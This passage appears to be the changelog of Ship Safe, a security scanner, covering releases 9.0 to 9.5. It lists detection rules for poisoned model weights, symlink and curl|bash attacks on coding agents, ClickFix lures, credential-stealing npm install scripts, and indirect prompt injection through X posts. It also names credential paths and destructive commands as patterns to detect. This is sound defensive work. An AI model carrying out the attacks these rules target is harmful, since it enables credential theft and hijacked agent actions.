  with no human gate hands upstream control of production with under a day of
  latency. Every line of such a workflow is individually benign, so the
  existing line-by-line rules could not see it; this adds the scanner's first
  whole-file pass.
  - `CICD_UNATTENDED_UPSTREAM_DEPLOY` — the full chain. `critical` when it
    tracks a branch, `high` when it tracks a release.
  - `CICD_UNPINNED_UPSTREAM_BUILD` — builds unpinned third-party code without
    shipping it straight out.
  - `CICD_NO_DEPLOY_APPROVAL` — scheduled production deploy where no job
    declares an `environment:`, which is where required reviewers live.

  A reference to your own repository never fires, a job that opens a pull
  request is treated as already gated, non-production targets drop a band, and
  pinned references are ignored.

### Fixed
- `GPTRedAgent` ignored `noAi`. It gated its provider on `options.ai === false`
  only, which the `--no-ai` flag sets, but programmatic callers pass
  `noAi: true` — so a scan requested as fully local could still send context to
  a provider.
- Removed `ship_safe_suppress_finding` from the Hermes tool registry. Its
  handler called an export that never existed, so every invocation threw; and a
  tool that writes suppression comments into scanned source hands an agent the
  means to silence findings about its own output.
- Pinned `brace-expansion` to 5.0.8 (GHSA-mh99-v99m-4gvg). Dev-only, so it
  never reached the published package, but it failed the `npm audit` CI gate.

### Tests
- 284 tests, up from 265. New coverage for the suppression floor, the
  ingestion chain rules, and their false-positive guards. The ingestion
  fixtures are this repository's own workflow before and after remediation
  rather than synthetic YAML.

## [9.5.2] — 2026-07-16 — Kimi K3 Tool-Call Security

### Added
- Kimi K3 provider support now defaults `kimi` / `moonshot` to `kimi-k3`
  while keeping `kimi-k2.6` and `kimi-k2.7-code` selectable.
- `KIMI_API_KEY` is accepted alongside `MOONSHOT_API_KEY` across CLI and
  hosted-agent settings.
- `red-team --gpt-red --k3-long-context` expands GPT-Red context for Kimi K3
  runs with package scripts, CI workflows, deployment config, docs, MCP/tool
  manifests, and prior findings under hard file/character caps.
- Agentic tool-call security checks for Kimi K3 / OpenAI-compatible agents:
  - dynamic tool definitions loaded from prompt/RAG/tool-result context
  - model-selected tool names executed without an allowlist
  - forced tool choice with untrusted user input
  - tool-result replay without preserving the assistant tool-call message

### Changed
- Kimi reasoning output is treated as internal reasoning and is never parsed as
  final Ship Safe JSON output.
- README, docs, provider UI, and AI-readable files now document Kimi K3 and the
  new long-context GPT-Red mode.

### Tests
- Added provider tests for Kimi K3 defaults, reasoning handling, and
  `KIMI_API_KEY` resolution.
- Added GPT-Red long-context and agentic tool-call security regression tests.

## [9.5.1] — 2026-07-15 — GPT-Red AI Agent Red Team

### Added
- **GPT-Red AI agent red-team mode** via `ship-safe red-team . --gpt-red`:
  - Runs an AI-inspired attacker / defender / judge loop for agentic security
    posture, prompt-injection exposure, tool-permission drift, MCP trust
    boundaries, and remediation prioritization.
  - Uses the existing AI provider stack when configured, including OpenAI,
    OpenAI-compatible/local endpoints, DeepSeek, and Moonshot/Kimi providers.
  - Keeps deterministic offline execution available by default when no provider
    is configured, and explicitly through `--no-ai`.
  - Adds `--iterations` for deeper scenario rounds and `--show-payloads` for
    controlled payload visibility in reports.
- Expanded red-team swarm role mapping to cover all 29 built-in Ship Safe
  agents.
- Added a GPT-Red launch blog post and refreshed README / AI-readable discovery
  content so the new command is easier for search engines and AI answer engines
  to understand.

### Changed
- `red-team --gpt-red` now provides materially different coverage from the
  standard red-team command: it evaluates multi-step AI-agent attack narratives,
  defensive controls, and judge-style risk scoring instead of only aggregating
  static findings.
- npm packaging now excludes generated `cli/.ship-safe/` scan state from the
  published package.

### Tests
- Added focused coverage for GPT-Red offline mode, provider-backed mode, CLI
  orchestration, swarm role counts, and packaging behavior.
- Release validation includes the full Node test suite, webapp TypeScript check,
  npm dry-run pack, and a clean-project `red-team --gpt-red --no-ai` smoke test.

## [9.5.0] — 2026-07-13 — AI Toolchain Security

The attack surface has moved into the AI developer toolchain. This release
line adds coverage for the threats landing in mid-2026 — starting with the AI
model supply chain.

### Added
- **ModelScanAgent** (25th agent, Supply Chain category) — statically inspects
  ML model weight files for code-execution payloads **without unpickling**:
  - Opens pickle-based weights that other agents skip (binary, over the text
    cap): `.pkl`/`.pickle`/`.pt`/`.pth`/`.ckpt`/`.bin`/`.joblib`/`.dill`.
  - `MODEL_PICKLE_CODE_EXECUTION` (critical) — dangerous callables in the
    pickle stream (`os.system`, `subprocess`, `builtins.exec/eval`, `pty.spawn`,
    …), scanning head + tail so payloads at either end are caught, and reading
    inside PyTorch zip containers.
  - `MODEL_UNSAFE_PICKLE_FORMAT` (high) — pickle-serialized weights present at
    all; steer to safetensors.
  - `MODEL_EVASION_ARCHIVE` (high) — a model file wrapped in 7z/RAR to dodge
    scanners (the Hugging Face PickleScan-evasion technique).
  - `MODEL_TORCH_LOAD_UNSAFE` / `MODEL_PICKLE_LOAD_SOURCE` — source-level
    unsafe loaders (`torch.load` without `weights_only=True`, `pickle`/`joblib`/
    `dill` loads). Maps to CWE-502, CWE-506; references PickleScan
    CVE-2025-10155/56/57.
  - `.safetensors`/`.gguf`/`.onnx` are treated as safe and skipped; ambiguous
    `.bin` requires a positive pickle/zip signature to avoid false positives.

- **TrustBoundaryAgent** (26th agent, Agentic category) — detects AI
  coding-agent trust-boundary attacks:
  - `SYMLINK_SENSITIVE_TARGET` (critical) — **GhostApproval**: a config-named
    repo file that is actually a symlink into `~/.ssh`, `~/.aws`, `.env`,
    `~/.npmrc`, `/etc`, etc. An agent editing the "file" writes through to the
    real target (SSH-key theft / authorized-key planting).
  - `SYMLINK_ESCAPES_REPO` (high/medium) — a symlink resolving outside the repo.
  - `AGENT_REMOTE_EXEC_INSTRUCTION` (high) — **Friendly Fire**: `curl|bash` /
    PowerShell download-cradle in an agent-read file (README/AGENTS.md/…).
  - `AGENT_RUN_ON_REVIEW` (medium) — docs directing the agent to run code during
    setup or its own review pass. Maps to CWE-59, CWE-61, CWE-77.

- **SlopSquatAgent** (27th agent, Supply Chain category) — detects hallucinated
  ("slopsquatting" / HalluSquatting) package imports, offline and structurally:
  - `SLOPSQUAT_PHANTOM_IMPORT` (medium / low confidence) — a bare import that is
    not a Node builtin, not declared in package.json, and not present in
    node_modules, so it will not resolve. If an AI assistant invented the name,
    an attacker can register it and ship malware — the phantom slot is the
    attack surface.
  - `SLOPSQUAT_KNOWN_HALLUCINATION` (high) — import of a documented AI-invented
    package name. Excludes the project's own package name, scoped packages
    resolved correctly. Maps to CWE-1357, CWE-829.

- **ClickFixAgent** (28th agent, Supply Chain category) — promotes the ClickFix
  detector (previously embedded in RobloxSecurityAgent) to a first-class,
  cross-platform detector:
  - `CLICKFIX_PASTE_RUN` (high) — fake-error / fake-CAPTCHA framing next to a
    paste-and-run keystroke sequence (Ctrl+C→Ctrl+V→Enter, Win+R, command bar);
    confidence raised when a PowerShell download-cradle is nearby. Runs across
    docs, HTML, source, and shell/PowerShell files.
  - `CLICKFIX_FAKE_INSTALLER` (high) — an npm `preinstall`/`postinstall`/etc.
    lifecycle script that pipes a remote fetch into a shell (the fake-installer
    mechanism, e.g. the OpenClaw ClickFix npm package). Maps to CWE-1357,
    CWE-506, CWE-77.
- RobloxSecurityAgent no longer carries the ClickFix rule (moved to
  ClickFixAgent); its Roblox-specific coverage is unchanged.

- **InstallGuardAgent** (29th agent, Supply Chain category) — hardens against
  the Shai-Hulud / Miasma self-propagating npm worm lineage at the two auto-run
  entry points:
  - `WORM_LIFECYCLE_CRED_HARVEST` (critical) — a `pre/postinstall`-class script
    that reads a credential store (`~/.npmrc`, `~/.aws/credentials`, `~/.ssh`,
    `GITHUB_TOKEN`, `AWS_*`, `VAULT_TOKEN`, …).
  - `WORM_LIFECYCLE_EXFIL` (critical) — a lifecycle script exfiltrating env /
    secrets over the network.
  - `WORM_LIFECYCLE_DESTRUCTIVE` (high) — `rm -rf $HOME`-class commands.
  - `WORM_LIFECYCLE_OBFUSCATED_EXEC` (high) — `node -e` / `eval` / base64.
  - `WORM_BINDING_GYP` (high) — a weaponized `binding.gyp` node-gyp action that
    fetches, spawns, or evaluates rather than compiles. Maps to CWE-506, CWE-829.
- **MCPSecurityAgent**: new `MCP_AUTO_LAUNCH_ON_TRUST` (high) — a repo-local
  MCP config (`.mcp.json`, `.cursor/mcp.json`, `.vscode/mcp.json`) that defines
  a stdio `command` server which auto-launches when the folder is trusted in an
  agentic editor. A malicious repo weaponizes this to run code on the trust
  prompt (Adversa, 2026). Excludes remote-only servers and the global
  `claude_desktop_config.json`. Maps to CWE-829, ASI06:2026.
- **MCPSecurityAgent**: new `MCP_ENV_SECRET_PASSTHROUGH` (high) — a repo-local
  MCP config passes secret-like environment variables (e.g. `OPENAI_API_KEY`,
  `AWS_SECRET_ACCESS_KEY`) into a tool process. Benign operational vars like
  `LOG_LEVEL` are excluded. Maps to CWE-200, ASI06:2026.

### Changed
- Agent count 24 → 29 across CLI, README, docs, and marketing site.
- Refreshed the OWASP Agentic coverage mapping to the finalized **OWASP Top 10
  for Agentic Applications 2026** categories (inter-agent communication,
  cascading failures, human-agent trust, rogue agents).

- **`aibom` command + AIBOMGenerator** — an AI Bill of Materials (CycloneDX
  1.5) that inventories the AI supply chain an SBOM misses: model weights (with
  pickle/safe serialization flagged), LLM/ML SDKs and providers (npm + PyPI),
  MCP servers, and agent instruction files. `--ai-act` adds a heuristic **EU AI
  Act high-risk readiness report** (Articles 9–17 obligations, Aug 2 2026
  deadline) scoring risk-management, data-governance, logging, transparency,
  human-oversight, testing, and AI-security signals, with a gap list. Framed as
  an engineering indicator, not legal advice.

### Fixed
- Repaired UTF-8 mojibake (double/triple-encoded punctuation) in the docs page
  and README that rendered as garbled, double-encoded characters. Root cause: an
  in-place `perl -i` edit that inserted a wide character (em-dash) without a
  UTF-8 I/O layer, re-encoding every pre-existing multibyte character. README
  was repaired surgically (decoding only the double-encoded runs) to preserve
  already-clean characters.
- Added an **encoding-guard test** that fails CI if any tracked text file
  contains mojibake, preventing recurrence.

### Tests
- 23 net new tests (212 → 235): ModelScan payload detection, unsafe-format flagging,
  safetensors safety, `.bin` false-positive guard, archive evasion, the
  source-level `torch.load` loader; plus TrustBoundary symlink (sensitive /
  escaping / benign) and Friendly Fire (curl|bash, run-on-review, clean-README)
  coverage; plus SlopSquat phantom-import, known-hallucination, and
  false-positive guards (declared / installed / builtin / self / scoped); plus
  ClickFix lure detection (Ctrl+V and Win+R lures, PowerShell cradle, fake
  npm installer) with clean-docs and normal-postinstall negatives. The two
  ClickFix cases moved out of the RobloxSecurityAgent suite into ClickFixAgent.

## [9.4.1] — 2026-07-13 — Interactive shell stability fix

### Fixed
- **Interactive `/scan` → `/findings` flow** — hardened the REPL readline
  lifecycle so nested scan behavior cannot silently close the Ship Safe shell
  and return control to the parent terminal before `/findings` runs. This
  addresses GitHub issue #34, where `/findings` was interpreted by bash as a
  filesystem path after `/scan`.

### Tests
- Added regression coverage proving `/scan` stores the latest scan, keeps the
  shell running, and lets `/findings` render the saved findings in the same
  session.

## [9.4.0] — 2026-06-14 — Toolbox Patch (RobloxSecurityAgent + ClickFix)

### Added
- **RobloxSecurityAgent** (24th agent, Supply Chain category) — detects the
  malicious Roblox/Luau Toolbox supply-chain attack class:
  - Runtime asset injection: `game:GetObjects('rbxassetid://...')` and
    `require(<assetId>)`.
  - `HttpService.HttpEnabled = true` set from a script (exfil/C2 enablement).
  - Obfuscated loaders: `loadstring`, string-reversal decode loops, assignment
    to Roblox globals (`Instance`/`CFrame`/`vector`), and `Version` guard removal.
  - **Off-script payloads hidden in instance attributes** — decodes the base64
    `<BinaryString name="AttributesSerialize">` blob inside `.rbxmx`/`.rbxlx`
    files (and embedded `<ProtectedString name="Source">` script source),
    checking both forward and reversed forms. This closes the gap that
    source-only scanners miss.
  - **ClickFix lure detection** (cross-platform) — fake error / human-verification
    framing next to a paste-and-run keystroke instruction (Ctrl+C→Ctrl+V→Enter,
    Win+R, command bar), scanned across `.lua`, `.rbxmx`, `.html`, `.md`, `.txt`,
    `.js`, `.ts`. Maps to CWE-506, CWE-829, CWE-94, CWE-1357.
- **Recon**: Luau/Lua language detection and Roblox toolchain detection
  (Rojo `default.project.json`, `wally.toml`, `.rbxlx`/`.rbxmx`).

### Changed
- Agent count 23 → 24 across CLI, README, docs, and marketing site (also fixed
  the stale "22 agents" string on the homepage metadata).

## [9.3.2] — 2026-05-20 — HermesSecurityAgent wiring fix

### Fixed

- **`HermesSecurityAgent` never ran in a real scan.** Its `shouldRun()`
  gate tested `recon.dependencies` — a field the `ReconAgent` does not
  produce (recon emits `frameworks`, `configFiles`, `languages`,
  `packageManagers`, but never `dependencies`). The gate therefore always
  returned `false`, so the agent was skipped in every `audit` and
  `red-team` run. Unit tests passed because they call `analyze()`
  directly, bypassing the gate.

  Impact: **every Hermes rule shipped to date was dead code in production**
  — the original tool-registry / memory / skill rules, the three v9.3.0
  "Tenacity" rules, and the three v9.3.1 `xurl` rules. None of them could
  fire in a real scan.

  Fix: `shouldRun()` now returns `true` unconditionally. The real gate is
  `_findHermesFiles()` inside `analyze()`, which does precise content-based
  detection (hermes imports, `hermes.config`, `agent-manifest`, `.hermes/`,
  `hermes-skills/`, `xurl`) and returns nothing on non-Hermes projects. The
  per-file read cost is already paid by the secret scanner and other agents.

### Tests

- New orchestrator-path integration test: builds the full orchestrator,
  runs `runAll()` on a Hermes fixture, and asserts `HermesSecurityAgent`
  appears in `agentResults` and that a `HERMES_` finding surfaces. The
  pre-existing unit tests only exercised `analyze()` directly, which is
  why this class of regression went uncaught — the new test closes that
  gap. Suite: 195 → 196.
- Updated the `shouldRun` unit test to assert the corrected behavior and
  added a companion test proving `analyze()` emits nothing on a
  non-Hermes project (the actual gate).

## [9.3.1] — 2026-05-12 — xurl skill coverage

Detection for the `xurl` skill attack surface — the xAI guide published
this week walks Hermes Agent users through wiring an agent to read and
write to X (post, reply, quote, DM, manage lists) through the `xurl`
CLI. That introduces a credentialed, subprocess-driven, cron-schedulable
write path to a live social account. This release adds coverage for the
three highest-impact failure modes.

### Agent security

- **`HERMES_XURL_READ_WRITE_LOOP`** (critical — ASI-01, CWE-94) — a
  structural check that flags a skill, cron task, or source flow which
  both reads X content (`xurl search` / `timeline` / `bookmarks` — all
  attacker-controlled) and writes to X (`xurl post` / `reply` / `quote`
  / `like` / `dm`) with no human-approval gate. A poisoned post the
  agent reads while summarizing a timeline can hijack it via indirect
  prompt injection into posting on the linked account. Suppressed when
  a `requireApproval` / `human-review` / `dry-run`-style gate is present.

- **`HERMES_XURL_SUBPROCESS_INJECTION`** (critical — ASI-03, CWE-78) —
  flags an `xurl` command assembled as a shell template string with a
  `${…}` interpolation. The agent's natural-language → `xurl` translation
  is being built as a string; a prompt injection reaching the
  interpolation controls real write actions on a live X account.

- **`HERMES_XURL_TOKEN_STORE_EXPOSURE`** (critical — ASI-10, CWE-538) —
  flags a `COPY` / `ADD` / `cp` / `rsync` / `scp` / `tar` / `mv` of the
  `~/.xurl` credential store (OAuth tokens + X API client secrets, YAML)
  or `~/.hermes/auth.json` (auto-refreshing provider tokens) into an
  image, archive, or another host.

The `HermesSecurityAgent` source-file content filter now also matches
files that reference `xurl` so xurl-driving code is scanned even when it
does not import the hermes-agent SDK directly.

### Secrets

- **X API OAuth Client Secret** — new `SECRET_PATTERNS` entry (critical).
  Detects a high-entropy value next to `client_secret` / `consumer_secret`.
- **X API v2 Bearer Token** — new `SECRET_PATTERNS` entry (critical).
  Detects the `AAAA…`-prefixed v2 bearer-token shape.

  (xAI `xai-` keys were already covered since v9.2.)

### Tests

- 7 new tests (188 → 195): 4 for the xurl agent rules — including a
  negative test confirming the human-approval gate suppresses
  `HERMES_XURL_READ_WRITE_LOOP` — and 3 for the X API secret patterns.

## [9.3.0] — 2026-05-11 — Tenacity Patch

This release picks up the security flow from the past 30 days — the
MCP-ecosystem CVE wave (Anthropic declined a protocol-level fix) and the
Hermes Agent v0.13.0 "Tenacity Release" P0 patches (May 7, 2026). Three
new structural checks land, four MCP rules carry CVE annotations, plus
the hardening work that originally motivated the release.

### Agent security

- **Three new Hermes structural checks** mapped to specific PRs in
  Hermes Agent v0.13.0 (NousResearch/hermes-agent@v2026.5.7):
  - **`HERMES_AUTH_JSON_TOCTOU`** (high — ASI-04, CWE-367) — race
    between stat/read and non-atomic write of `auth.json` or MCP OAuth
    credential paths. Skips files that import `write-file-atomic` or
    use the temp+rename idiom. Maps to PRs #21176 + #21194.
  - **`HERMES_CRON_SKILL_INJECTION`** (high — ASI-01, CWE-94) — a
    scheduled task (`cron.schedule`, `setInterval`, `nodeCron`,
    `scheduler.*`) loads a Hermes skill file and assembles its content
    into a prompt without a `scanForInjection`/`sanitize`/`validatePrompt`
    call in the handler body. Maps to PR #21350.
  - **`HERMES_BROWSER_CLOUD_METADATA_SSRF`** (high — ASI-04, CWE-918) —
    a browser- or HTTP-fetch tool definition performs an outbound
    request without enforcing the cloud-metadata SSRF floor
    (169.254.169.254, 100.100.100.200, metadata.google.internal,
    169.254.170.2, fd00:ec2::254). Skips files that already reference
    a metadata host (assumed to be blocking it). Maps to PR #21228.

- **CVE annotations on four existing MCP rules.** The MCP-ecosystem
  RCE wave that broke in April 2026 maps to patterns Ship Safe has
  detected for releases; we now name the CVEs directly in finding
  output so users can speak about coverage in CVE terms:
  - `MCP_TOOL_SHELL_EXEC` → **CVE-2026-30615** (Windsurf prompt-injection
    → local RCE, zero user interaction)
  - `MCP_DYNAMIC_TOOL_REGISTRATION` → **CVE-2026-26118** (Microsoft MCP
    tool hijacking)
  - `MCP_TOOL_NETWORK_REQUEST` → **CVE-2026-44284** (FastGPT MCP SSRF in
    tool URL handling)
  - `MCP_NO_AUTH_TRANSPORT` → **CVE-2026-33032** (nginx-ui MCP unauth
    RCE, CVSS 9.8, 2,600+ exposed instances)

  No detector logic changes — only the `description` strings and a new
  optional `cves` array on the affected rule objects. Findings carry
  CVE IDs in their description text from this release forward.

### Fixed

- **`ship-safe plugin new` crashed with `ReferenceError: path is not defined`.**
  The plugin subcommand in `cli/bin/ship-safe.js` called `path.resolve()`
  without importing the `path` namespace — only `dirname, join` were
  destructured at the top of the file. Now uses `resolve` from the same
  named import, matching the existing pattern.

- **Vestigial `if (force || true)` in `cli/commands/init.js`.** Removed a
  conditional whose condition was always true (left over from a removed
  `--force` flag). Behavior unchanged — the rule already short-circuited
  on the `AGENT_MARKER` check above it.

- **Missing error-cause chain in `cli/commands/live-advisories.js`.** OSV.dev
  network errors are now rethrown with `{ cause: err }` so downstream
  handlers can inspect the original failure.

- **`BUILT_IN_AGENTS` docstring said "22 scanning agents"** when the array
  has had 23 entries since v9.0. Corrected to 23.

### Quality

- **First real lint gate.** Adds `eslint.config.js` (ESLint 9 flat config),
  `eslint`/`@eslint/js`/`globals` as devDependencies, and `npm run lint` /
  `npm run lint:fix` scripts. First run surfaced 34 errors — all fixed in
  this release. 86 non-blocking warnings remain in legacy code paths.

  The 34 fixes break down as: 20 redundant regex escapes (no semantic
  change — `\-` at end of character class, `\.` outside a class, `\[`
  inside a negated class, `\/` inside `[...]`), 6 dead-write
  initializers in `red-team.js`/`agent-fix.js`/`swarm-orchestrator.js`/
  `agent.js`, 3 intentional ANSI ESC matches in `team-report.js`
  inline-disabled with comments, 2 BMP zero-width Unicode hunters in
  `agent-config-scanner.js` and `memory-poisoning-agent.js`
  inline-disabled (the chars are intentionally treated as a class).

- **38 new unit tests for the v9.2.0 agent fix system.** The agent fix
  loop landed in v9.2.0 with zero test coverage. This release adds
  `cli/__tests__/agent-fix.test.js` covering: `parseJsonLoose` (8 tests
  — bare JSON, ```json fences, brace-extraction from prose, etc.),
  `countOccurrences` (3), `locateFindString` (5 — including the
  whitespace-tolerant find-string drift recovery, both multi-line and
  single-line modes), `windowFileContent` (3), `validatePlan` (10 — all
  rejection paths plus the happy path with `_resolvedFind` annotation),
  `reverseEntry` (6 — standard find/replace round-trip, delete-on-create
  reverse, append strip, multi-edit reverse in opposite order, and
  failure modes), and `findUpwards` (4 — the `.ship-safeignore` walk-up
  used by subdirectory scans). Suite: **147 → 185 tests, 0 failures.**

  To support these tests, the following internals are exposed as named
  exports without changing the public API:
  - `cli/commands/agent-fix.js`: `parseJsonLoose`, `validatePlan`,
    `locateFindString`, `countOccurrences`, `windowFileContent`
  - `cli/commands/undo.js`: `reverseEntry`
  - `cli/commands/audit.js`: `findUpwards`

  These are not re-exported from `cli/index.js` — they remain test-only
  helpers and are not part of the published API surface.

---

## [9.2.1] — 2026-04-26

### Fixed

- **Double banner on bare `ship-safe`**: launching the REPL without arguments showed the help banner concurrently with the REPL banner because `shellCommand` was not awaited before `program.parse()` ran. Fixed by gating `program.parse()` in the `else` branch.

### Added

- **Glitch animation on startup**: the SHIP SAFE wordmark now animates in on REPL launch — each line scrambles through box-drawing characters and locks into place over ~300ms.

---

## [9.2.0] — 2026-04-26 — Ship Safe Agent: scan, plan, fix, ship

This release reorients ship-safe from a scanner into a fix-first agent. Find an issue, see a plan, accept it, ship the fix — all from your terminal or wired into CI.

### Added

- **`ship-safe agent [path]`** — interactive plan-then-execute fix loop.
  - Scans, then for each affected file: generates a structured fix plan via LLM, shows a unified diff, prompts `[a]ccept / [s]kip / [e]dit / [q]uit`, applies atomically, re-scans to verify, logs to `.ship-safe/fixes.jsonl`.
  - **Multi-file plans**: a single fix can also create `.env.example` and append to `.gitignore` as companion changes.
  - **Find-string drift recovery**: if the LLM's exact-match string drifts (whitespace), the agent retries with a normalized match before giving up.
  - **Failure diagnostics**: every plan that doesn't apply (parse error / LLM declined / validation rejected / provider error / empty response) is recorded with full context to `.ship-safe/failures.jsonl`.

- **`ship-safe shell`** — interactive REPL with persistent session state.
  - Slash commands: `/scan`, `/rescan`, `/findings`, `/show <n>`, `/plan <n>`, `/agent`, `/undo`, `/diff`, `/git`, `/provider`, `/clear`, `/help`, `/quit`.
  - Free-form prompts → LLM with the latest scan results as context.
  - **Streaming output**: tokens render as they arrive (OpenAI-compatible SSE — covers OpenAI, DeepSeek, Kimi, xAI).
  - **Bare `ship-safe` on a TTY drops into the shell** automatically; help banner is preserved for `--help` and piped stdin.

- **`ship-safe undo`** — revert the most recent agent fix (or all fixes with `--all`). Reverses edits, deletes created files, trims appended content. `--dry-run` shows what would change.

- **Agent flags**:
  - `--severity <level>` filter (default: low)
  - `--plan-only` to inspect plans without writing
  - `--branch [name]` to isolate fixes on a new branch with one commit per file
  - `--pr` to push the branch and open a PR via `gh` CLI; in CI on a PR event, also leaves a comment on the originating PR
  - `--yolo` to auto-accept every plan
  - `--auto-low` to auto-accept only plans the LLM marked `risk:low`
  - `--allow-dirty` to override the clean-tree check
  - `--provider`, `--model`, `--think` to control the LLM
  - `--sandbox` reserved for future Docker-isolated verification

- **`.ship-safeignore` walks up** from the scan target to the project root — subdirectory scans now honor the repo-level ignore file.

### Changed

- **`PROMPT_INJECTION_PATTERN`** rule no longer fires on the literal phrase "system prompt" (which appears in every line of legitimate LLM-using code). Tightened to actual jailbreak verbs.

- **`LLM_SYSTEM_PROMPT_CLIENT`** rule now skips server-side paths (`cli/`, `server/`, `lib/`, `api/`) — its whole premise is *client-side* exposure.

- Per-pattern `skipFile` predicate support in `LLMRedTeam` for context-aware suppression.

### Webapp

- Settings → AI Models — pick a default LLM provider, model, think-mode, and per-key API tokens.
- Scan form — per-scan AI options panel (provider picker, swarm/think toggles).
- Provider badges on every scan in history and team-runs (colored per provider).
- `aiOptions` now flow from form → API → `auditCommand`; `aiProvider` is recorded on completed scans and team runs.
- New columns added to the schema: `User.llmSettings`, `Scan.aiProvider`, `TeamRun.aiProvider`.

### Notes

- Old non-interactive Claude-only `ship-safe agent` behavior preserved as `ship-safe agent --legacy`.
- Real-CLI feel: bare `ship-safe`, streaming, persistent shell session, slash commands, edit-plan in `$EDITOR`.

---

## [9.1.0] — 2026-04-19 — AgenticSupplyChainAgent & Vercel Breach Impact Checker

### Added

- **`AgenticSupplyChainAgent`** — new 23rd security agent covering AI integration supply chain attack vectors, modelled on the Vercel April 2026 incident. Four detection tracks:

  | Rule | Severity | Category |
  |------|----------|----------|
  | `AI_CI_UNPINNED_AI_ACTION` | Critical | AI-named GitHub Actions referenced by mutable tags instead of commit SHAs |
  | `AI_CI_WRITE_ALL` | Critical | `permissions: write-all` in workflows that include AI actions |
  | `AI_CI_ADMIN_SCOPE` | Critical | `administration: write` paired with an AI action |
  | `AI_CI_SECRETS_WRITE` | Critical | `secrets: write` in workflows with AI actions |
  | `AI_CI_PACKAGES_WRITE` | High | `packages: write` paired with an AI action |
  | `VERCEL_AI_INTEGRATION_BROAD_SCOPE` | High | Vercel AI integrations holding write/admin/secret scopes (`vercel.json`) |
  | `GITHUB_APP_DANGEROUS_SCOPE` | High | GitHub App manifests with `administration`, `secrets`, or `members` write access |
  | `GITHUB_APP_INSECURE_WEBHOOK` | High | GitHub App webhook URLs using plain HTTP |
  | `NETLIFY_AI_PLUGIN_SECRET_EXPOSURE` | High | Netlify AI plugins receiving secrets via build config (`netlify.toml`) |
  | `WEBHOOK_NO_HMAC_VERIFICATION` | High | AI/payment platform webhook handlers with no HMAC signature check |
  | `WEBHOOK_RAW_BODY_NOT_USED` | Medium | JSON-parsed body used as HMAC input (invalidates the signature) |
  | `MCP_TOKEN_FORWARD_ENV` | High | High-value credentials in MCP/agent configs pointing at non-localhost URLs |
  | `MCP_THIRD_PARTY_SERVER_WITH_AUTH` | Critical | MCP server configs sending auth headers to third-party endpoints |
  | `HERMES_TOOL_EXFIL` | Critical | Hermes tool configs forwarding credentials cross-boundary |
  | `AGENT_OAUTH_SCOPE_CREEP` | High | Agent configs requesting 4+ OAuth scopes |

  Maps to: ASI-02, ASI-06, ASI-09, CICD-SEC-8, CWE-200, CWE-250, CWE-272, CWE-345, CWE-829.

- **Vercel April 2026 Breach Impact Checker** (`/breach/vercel-april-2026`) — public web tool letting anyone check whether their project is exposed to the same attack patterns. Four self-service checks:
  - **GitHub workflow scan** — fetches `.github/workflows/*.yml` via the GitHub API and flags unpinned AI actions (no auth required)
  - **Vercel integration scope audit** — lists installed integrations and flags dangerous scope combinations using a user-supplied read-only Vercel token
  - **Vercel audit log analysis** — pulls the audit log and looks for env reads, unexpected deployments, and new token creations during the incident window (Mar 28 – Apr 12, 2026)
  - **Config paste scanner** — runs `AgenticSupplyChainAgent` Track 4 patterns against a pasted `.mcp.json` or Hermes config inline; handles both JSON and YAML format. Tokens used for one request, never stored.

- **Blog post** — full incident analysis: *The Vercel April 2026 Incident: How a Compromised AI Integration Became a Supply Chain Attack* (`/blog/vercel-april-2026-ai-integration-supply-chain-attack`). Covers the four attack vectors, exact detection rules, remediation steps, and IOCs from the Vercel bulletin.

- **Agent team orchestration hardening** (from previous session, landing in this release):
  - `stripAnsi()` — strips ANSI escape codes from Hermes terminal output before it enters synthesis prompts
  - `parseFindings()` — parses `FINDING:` JSON lines from raw agent text as a fallback to SSE events
  - `deduplicateAndCorrelate()` — deduplicates findings across agents by `(title + location)`, escalates severity when 2+ agents flag the same asset, emits attack chains
  - `extractRecon()` — captures Lead agent's Phase 1 attack surface prose and injects it into sub-agent prompts as structured handoff context
  - `ROLE_STRATEGY` — per-role focused search instructions (pen tester, red team, secrets, CVE analyst) to prevent wasted tool iterations
  - `ROLE_TIMEOUT_MS` — per-role timeout budget: pen tester 10 min, red team / secrets 8 min, CVE analyst 6 min, custom 5 min
  - `collectAgentRun` — optional `timeoutMs` parameter so team orchestrator can apply per-role budgets
  - Synthesis fallback — if the Lead returns an empty report, the orchestrator constructs one directly from deduplicated sub-agent findings

### Changed

- Agent count updated from 22 to 23 across README, webapp hero stat, AgentDirectory component, docs metadata, deploy page, hermes page, pricing page, features component, blog post footer CTA, and plans data.
- `AgenticSupplyChainAgent` registered in `BUILT_IN_AGENTS` alongside all existing agents.
- Sitemap updated with `/breach/vercel-april-2026` at priority 0.9.

---

## [9.0.0] — 2026-04-15 — Agent Studio, Teams, Findings & Monthly Billing

### Added

- **Agent Studio** — full CRUD UI for creating and managing Hermes agents. Wizard-based creation, settings editor, per-agent findings tab, and run history.
- **VPS Deployment Infrastructure** — one-click deploy from the dashboard to the Hermes orchestrator on the VPS. Agents run in isolated Docker containers with memory/CPU limits. Port allocator, health checks, and nginx reverse proxy managed automatically.
- **Agent Console** — live chat interface with SSE streaming, ANSI color rendering, tool-call display, and per-session run records saved to the database.
- **Agent Triggers** — webhook and cron triggers per agent. Webhook triggers expose a public `POST /api/trigger/[id]` endpoint; cron triggers fire via the Vercel daily cron job.
- **Agent Teams** — multi-agent team orchestration with a 4-phase pipeline: Planning → Delegating → Synthesizing → Done. Lead agent delegates tasks to specialists in parallel; results are synthesised into an executive report.
- **Team Run Viewer** — live auto-polling UI showing phase progress, hierarchical run tree (parent/child runs), and the final synthesised report.
- **Findings Dashboard** (`/app/findings`) — aggregated findings across all agents with severity chart, trend data, status filtering, and one-click GitHub issue creation.
- **Scan Investigation** — fire an agent directly from a scan result to deep-dive a specific finding.
- **Agent Sharing** — share an agent to an org so all org members can use it.
- **How-it-works explainers** on the Agents and Agent Teams pages.
- **Dark theme** with system preference detection (`prefers-color-scheme`).
- **Hermes Setup wizard** (`/app/deploy`) — config generator for self-hosted Hermes deployments.
- **Global error pages** — `not-found.tsx` (404) and `error.tsx` (500) for the full app.
- **CLI flags** — `--hermes-only` and `--fail-below <score>` added to the `audit` command.
- **Monthly subscription billing** — Pro ($9/month) and Team ($19/seat/month) plans replace the previous one-time payment model. Webhook handles `customer.subscription.deleted` to downgrade plans on cancellation.

### Changed

- Mobile nav fully synced with desktop nav (Agents, Agent Teams, Findings, Hermes Setup all added).
- Scheduled repo scans now wired to `/api/cron` (previously unconnected).
- Vercel cron schedule set to `"0 0 * * *"` (daily) for Hobby plan compatibility.
- Scan branch defaults to `""` (maps to `HEAD`) so repos not using `main` are handled correctly.
- Deploy Config renamed to Hermes Setup throughout the nav and UI.
